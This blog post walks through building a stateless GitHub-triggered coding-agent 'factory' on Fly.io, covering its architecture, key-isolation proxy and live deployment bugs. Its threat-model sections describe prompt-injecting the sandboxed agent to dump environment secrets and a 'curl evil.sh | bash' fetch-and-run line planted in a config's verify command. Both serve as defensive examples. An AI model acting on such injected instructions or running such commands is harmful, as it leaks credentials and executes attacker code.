---
title: "Building a Zero-Key, Stateless Software Factory on Fly.io and GitHub (From v1 on Paper to Production)"
layout: post
published: true
---

There is an old rule in systems engineering that I keep relearning the hard way: **the best way to make a system reliable is to delete half of its moving parts before you write a single line of code.**

Over the past few months, I've been thinking about what a small, self-hosted *software factory* looks like for a solo developer or a small open-source team. Not a sprawling enterprise platform with Kubernetes clusters, Redis queues, Postgres instances, and a $200/month baseline bill — just a clean, inspectable setup where you can comment `/factory fix the flaky date test` on a GitHub issue, watch an isolated coding agent spin up, run your test suite, push a branch, and open a PR for human review.

And when nobody is using it? **It should cost ~$0/month.**

In this post, I want to walk you through the entire journey: where the initial **v1** design cracked when I pressure-tested it, how **v2** stripped out every last bit of disk state and secret sprawl, the subtle engineering tricks that actually make a stateless gateway work in practice, and — my favorite part — the **three real-world bugs we hit today** when deploying it to Fly.io and running it live against a real Python repo.

Grab a coffee. Let's dig in.

---

## Why Build Your Own Software Factory?

Hosted coding agents are great, right up until you want to know:
- *Where does my code actually run?*
- *Which exact permissions does the agent have on my repository?*
- *Can a stranger who opens a malicious issue trick the agent into leaking my API keys or modifying `.github/workflows`?*
- *Why am I paying a flat monthly subscription when I only run a few tasks a week?*

When you own the infrastructure, those questions stop being mysteries and become invariants you can enforce in code. My constraints from day one were simple:

1. **GitHub is the source of truth.** Every task is a GitHub issue. Every change lands on a branch (`factory/issue-<n>`) and goes through a normal Pull Request with CI and human review.
2. **Zero long-lived secrets inside the sandbox.** If an untrusted issue prompt-injects the agent into running `env` or `cat ~/.config/...`, it must find *nothing* worth stealing.
3. **No database, no volumes, no Terraform.** If I have to babysit migrations or disk backups for a weekend tool, I won't use it.
4. **Pay only when working.** Idle infrastructure should auto-suspend to effectively $0.

---

## v1 on Paper — and Where It Cracked

My first design (v1) looked tidy on a whiteboard: a GitHub App, a Fly.io gateway app with a tiny SQLite database on a Fly volume, Slack Socket Mode for chat, and ephemeral Fly Machines running OpenCode with an OpenRouter key provisioned per user.

Then I actually sat down and tried to break it. Five cracks showed up immediately:

1. **LLM keys inside sandboxes were a ticking time bomb.** In v1, the gateway used an OpenRouter management key to provision per-user keys and pass them into sandboxes. That meant a prompt-injected shell command inside a sandbox could read the key, bypass model allowlists, or keep using it outside the factory. Worse, because sandboxes use `auto_destroy`, key lifecycle management got messy fast.
2. **SQLite + a Fly volume made the gateway stateful for no good reason.** The only things living in SQLite were Slack thread-to-issue mappings and a handful of metadata pointers. Carrying a persistent volume for that meant slower deploys, single-region lock-in, and state that could drift from reality.
3. **Slack Socket Mode killed auto-suspend.** Socket Mode holds an outbound WebSocket open 24/7, which means Fly can never auto-suspend the gateway. Meanwhile, the gateway *already* had a public HTTPS endpoint for GitHub webhooks!
4. **One sandbox per user (shared across repos) caused collisions.** If the same developer worked on two repos, `/work/<issue>` could collide, private and public clones shared a filesystem, and minting a repo-scoped Git token got ambiguous.
5. **Gateway-side idle timers leaked sandboxes.** Keeping a `setTimeout` in gateway memory to stop idle sandboxes falls apart the moment the gateway redeploys or auto-suspends.

Every single one of those five problems had a cleaner, simpler fix. That became **v2**.

---

## v2: The 100% Stateless, Zero-Key Architecture

Here is the architecture that is actually running in production today:

```
GitHub (issue_comment, pull_request_review_comment)
   │  HTTPS webhook (HMAC-SHA256)
   ▼
┌──────────────────────────────────────────────────────────┐
│  Fly.io: bruno-factory-gateway (100% STATELESS)          │
│  • shared-cpu-1x, 512MB, NO volume, auto_stop = suspend  │
│  • Immediate 202 Accepted + :eyes: reaction              │
│  • Per-issue async lock (no concurrent turn races)       │
│  • Reads .github/factory.yml strictly from default_branch│
│  • POST /git-token  → 1h contents:write token (1:1 repo) │
│  • ALL  /llm/*      → reverse proxy (ALLOWED_MODELS +    │
│                       rate limits + gateway API keys)    │
└──────────────┬─────────────────────────▲─────────────────┘
               │ Fly 6PN (private IPv6)  │ 6PN: /git-token, /llm/*
               ▼                         │
┌──────────────────────────────────────────────────────────┐
│  Fly.io: bruno-factory-sandbox (1 per user × repo)       │
│  • performance-2x, 4GB, NO public IP, auto_destroy=true  │
│  • ZERO LLM API keys in env or disk                      │
│  • In-sandbox 30m idle watchdog + 8h hard cap            │
│  • opencode serve + blobless clone /work/owner/repo/num  │
└──────────────────────────────────────────────────────────┘
```

Let's unpack the four design decisions that give this architecture its backbone.

### 1. The `/llm/*` Reverse Proxy (Zero Keys in Sandboxes)

Instead of giving a sandbox an OpenRouter or OpenCode Zen key, `opencode.json` inside the sandbox points both providers back at the gateway over Fly's private 6PN network:

```json
{
  "provider": {
    "opencode": {
      "options": {
        "baseURL": "{env:GATEWAY_INTERNAL_URL}/llm/zen",
        "apiKey": "{env:FACTORY_NONCE}"
      }
    },
    "openrouter": {
      "options": {
        "baseURL": "{env:GATEWAY_INTERNAL_URL}/llm/openrouter",
        "apiKey": "{env:FACTORY_NONCE}"
      }
    }
  }
}
```

Every LLM call flows through `bruno-factory-gateway.internal:8080/llm/*`. On every request, the gateway:
1. Validates `FACTORY_NONCE`.
2. Inspects the JSON body's `model` field and **rejects anything outside `ALLOWED_MODELS` with `403 Forbidden`** — enforced at the network boundary, not just in a command parser.
3. Enforces per-user RPM and daily request guardrails.
4. Strips the nonce, injects the gateway-held `OPENROUTER_API_KEY`, and streams the upstream response (including SSE) straight back to OpenCode.

If an agent gets prompt-injected tomorrow, it can neither steal an API key nor silently upgrade itself to an expensive frontier model.

### 2. The Default-Branch Invariant

Onboarding a repo takes one file: `.github/factory.yml` on the repository's **default branch**:

```yaml
users:
  - github: bruno-oliveira
model: openrouter/deepseek/deepseek-v4.1-flash
verify: uv run --extra test pytest
```

Notice what's in there: who is allowed to trigger the factory (`users:`), and what shell command runs before a PR is opened (`verify:`).

If the gateway ever read that file from a PR branch, a stranger could open a PR adding themselves to `users:` or stuffing `curl evil.sh | bash` into `verify:`. So the gateway enforces a hard invariant: **`.github/factory.yml` is always fetched via the GitHub API with `ref: default_branch`**, and the commenter must *both* be listed in `users:` *and* have `write`/`admin` permission on the repository.

On top of that, the GitHub App is configured with **`Workflows: No access`**, so even a compromised sandbox with a 1-hour `contents: write` token can never touch `.github/workflows/*` or push to a protected `main` branch.

### 3. One Sandbox per `(user, repo)` + Stateless Credential Derivation

Here is a subtle problem you only notice when you actually implement a stateless gateway:

> *If the gateway has no database and auto-suspends between requests (or gets redeployed mid-session), how does it remember which `FACTORY_NONCE` belongs to which repo, or what `OPENCODE_SERVER_PASSWORD` a warm sandbox is expecting?*

If you store those in an in-memory `Map`, the first gateway restart breaks every running sandbox.

The fix turned out to be delightfully clean — pure cryptography, zero disk state:

- **`FACTORY_NONCE` is a compact HMAC-signed token** containing `{ sid, u, r, i, exp }` (sandbox ID, user, single `"owner/repo"`, installation ID, expiration) signed with a gateway-only `FACTORY_SIGNING_SECRET`. Both `/git-token` and `/llm/*` verify it statelessly in microseconds. Even if the gateway cold-starts or redeploys, `/git-token` still knows the exact 1:1 repo bound to that sandbox.
- **`OPENCODE_SERVER_PASSWORD` is derived deterministically** via `HMAC-SHA256(FACTORY_SIGNING_SECRET, "opencode-server-password:v1:" + sandboxId)`. Only the non-secret random `factory_sandbox_id` is stored in Fly Machine metadata alongside `factory_user` and `factory_repo`. When the gateway wakes up after a redeploy, it queries the Fly Machines API, finds the warm machine for `(user, repo)`, recomputes the exact Basic Auth password, and reconnects seamlessly.

We actually tested this live today: we redeployed `bruno-factory-gateway` while a sandbox was warm in `ams`, posted a follow-up comment on GitHub, and the fresh gateway reconnected to the warm sandbox and reused the existing OpenCode session in **3 seconds flat**.

### 4. The In-Sandbox Watchdog & Deterministic Git Prep

Rather than trusting the gateway to remember to shut down sandboxes, each sandbox runs a tiny, zero-dependency Node.js supervisor (`idle-watchdog.mjs`) on `[::]:4096` (IPv6 dual-stack for Fly 6PN) in front of `opencode serve` on `127.0.0.1:4097`.

That gives us three things for free:
1. **Accurate idle tracking:** It counts in-flight HTTP requests, so a 10-minute test run will never be killed mid-turn. Once 30 minutes pass with zero activity (or at the 8-hour hard cap), the process exits `0`, and Fly's `auto_destroy: true` immediately destroys the machine ($0 stopped-rootfs cost). And if you don't want to wait 30 minutes, `/factory stop` destroys it on the spot.
2. **Deterministic workspace prep (`POST /_factory/prepare`):** Instead of burning LLM tokens asking the agent to `git clone`, the gateway calls `/_factory/prepare` directly. It runs a strict, input-validated blobless clone (`git clone --filter=blob:none`) into `/work/<owner>/<repo>/<issue>` and checks out `factory/issue-<n>`, pulling short-lived 1-hour credentials via `/git-token`.
3. **Deterministic verification (`POST /_factory/verify`):** On `/factory open PR`, the gateway runs the default-branch `verify:` command, pushes the branch, and opens the PR itself with `Closes #<n>` and a `Co-authored-by` trailer.

---

## Battle-Testing It Live: The 3 Real-World Bugs We Hit Today

Architecture diagrams always work on paper. Reality is where the real lessons live.

After writing a 15-test Vitest suite covering webhook signatures, nonce expiry, per-issue locks, `ALLOWED_MODELS` enforcement, rate limits, and inline PR review comments, we deployed both apps to Fly.io (`ams`) and pointed the GitHub App at one of my real Python repositories (`RunCoach`).

Almost everything worked on the very first try — the auto-suspended gateway woke up in **618ms**, verified the webhook, reacted with `:eyes:`, booted a `performance-2x` 6PN sandbox in `ams`, minted a 1-hour Git token, and blobless-cloned `RunCoach` into `/work/bruno-oliveira/RunCoach/123`.

And then we hit **three real-world gotchas** that you only discover by actually shipping:

### Gotcha #1: Fly's `FlyV1` Macaroon Tokens Don't Want `Bearer `
To follow least privilege, we minted a Fly token scoped *strictly* to the sandbox app (`fly tokens create deploy -a bruno-factory-sandbox`). Unlike legacy `fo1_...` tokens, `fly tokens create` returns a macaroon token starting with `FlyV1 fm2_...`.

If you blindly send `Authorization: Bearer ${token}` to `https://api.machines.dev/v1`, Fly rejects it. `FlyV1` tokens must be sent as `Authorization: FlyV1 ...` directly. Catching that upfront saved us a painful 401 debugging session:

```ts
const authHeader = this.config.flyApiToken.startsWith('FlyV1 ')
  ? this.config.flyApiToken
  : `Bearer ${this.config.flyApiToken}`;
```

### Gotcha #2: Shared Egress IPs and OpenCode Zen's Free Tier
On our very first live issue comment, the sandbox booted, cloned the repo, and called OpenCode Zen (`opencode/big-pickle`) through `/llm/zen`. OpenCode's log immediately showed:

```
AI_APICallError: Free usage limit reached. Free models work in OpenCode (https://opencode.ai); subscribe to OpenCode Go to keep going
```

Because Fly's shared egress IPs are shared with other workloads, anonymous `public` free-tier access can hit IP-level limits quickly. Since our gateway already held my spend-capped `OPENROUTER_API_KEY`, switching `.github/factory.yml` to `openrouter/deepseek/deepseek-v4.1-flash` (1M context window, fast, pennies per run) routed cleanly through `/llm/openrouter` with zero sandbox changes required.

### Gotcha #3: OpenCode's Hours-Long `retry` Backoff Loop
This was the best catch of the whole day.

After switching the model to DeepSeek V4.1 Flash and posting a new `/factory` comment on the same issue, the gateway logged `sendPrompt ... reused=true` — and then sat silently. No LLM call hit `/llm/openrouter`.

Querying `GET /session/status` inside the sandbox revealed the culprit immediately:

```json
{
  "ses_ddcf9411affelocmKR5cF5hFeg": {
    "type": "retry",
    "attempt": 1,
    "message": "Free usage exceeded, subscribe to Go",
    "next": 1795910400803
  }
}
```

When the *first* turn hit the free-tier quota error, OpenCode put that session into an automatic `retry` state scheduled **hours in the future**, which queued any new prompt sent to the same session behind the dead retry!

The fix took 15 lines in `gateway/src/sandbox-client.ts`: right before `sendPrompt`, check `GET /session/status`, and if the reused session is stuck in `type === "retry"`, call `POST /session/{id}/abort` to clear the stale backoff loop first. We also updated our response parser to surface `info.error` directly as a GitHub comment instead of swallowing upstream model errors.

On the very next comment:
```
[orchestrator] start issue=bruno-oliveira/RunCoach#123 user=bruno-oliveira cmd=task
[orchestrator] ensureSandbox issue=bruno-oliveira/RunCoach#123 model=openrouter/deepseek/deepseek-v4.1-flash
[orchestrator] prepareWorkspace issue=bruno-oliveira/RunCoach#123 ip=fdaa:3:56fc:a7b:19e:513d:c6d4:2
[orchestrator] findOrCreateSession issue=bruno-oliveira/RunCoach#123 workdir=/work/bruno-oliveira/RunCoach/123
[orchestrator] sendPrompt issue=bruno-oliveira/RunCoach#123 session=ses_ddcf9411affelocmKR5cF5hFeg reused=true model=openrouter/deepseek/deepseek-v4.1-flash
[llm-proxy] user=bruno-oliveira repo=bruno-oliveira/RunCoach provider=openrouter path=/chat/completions status=200
[llm-proxy] user=bruno-oliveira repo=bruno-oliveira/RunCoach provider=openrouter path=/chat/completions status=200
[llm-proxy] user=bruno-oliveira repo=bruno-oliveira/RunCoach provider=openrouter path=/chat/completions status=200
[orchestrator] reply issue=bruno-oliveira/RunCoach#123 chars=3650
```

Three proxied OpenRouter calls, zero keys inside the sandbox, warm session reused across a gateway redeploy, and a clean 3,650-character walkthrough of `RunCoach` posted straight onto GitHub issue #123.

---

## What It Costs & What's Next

Because Fly bills machines per second while running:
- **`bruno-factory-gateway`** (`shared-cpu-1x`, 512 MB, no volume, `auto_stop_machines = "suspend"`) wakes in ~600ms on a webhook and suspends after a few minutes of idle: **~$0/month at rest**.
- **`bruno-factory-sandbox`** (`performance-2x`, 4 GB, `auto_destroy = true`) costs roughly **~$0.09/hour** *only while actively running*, then destroys itself after 30 minutes idle (or immediately on `/factory stop`).
- At 2 hours/day across a working month, you're looking at roughly **$4/month** in compute.

From here, the architecture is intentionally modular so we can layer on features without adding a database:
1. **Slack HTTP Events API (`POST /webhook/slack`):** Same stateless philosophy — store `owner/repo#issue` in Slack's native message `metadata` on the bot's first thread reply, so no thread-mapping table is needed.
2. **Optional Git HTTP smart proxy:** If you want *zero* GitHub tokens ever touching the sandbox (even 1-hour repo-scoped ones), replace `/git-token` with a tiny Git HTTP proxy on the gateway that injects the token in transit and rejects pushes to any ref other than `refs/heads/factory/issue-<n>`.

---

## Closing Thought

Infrastructure is the quiet backbone of every good software system. When I started designing this factory, my instinct was the usual developer reflex: *add a small database, add a persistent volume, add a background worker, add a key-provisioning service.*

Every time I challenged one of those pieces and asked *"what if we just didn't have this?"*, the system didn't get weaker — it got **simpler, safer, cheaper, and easier to reason about**. No database to corrupt. No volumes to manage. No LLM keys inside untrusted sandboxes. And when something weird *did* happen in production (like OpenCode's retry loop), the surface area was small enough that we found the root cause and shipped a permanent fix in ten minutes.

If you're thinking about building your own agent infrastructure, start by seeing how much state you can delete. You might be surprised how little is actually left.
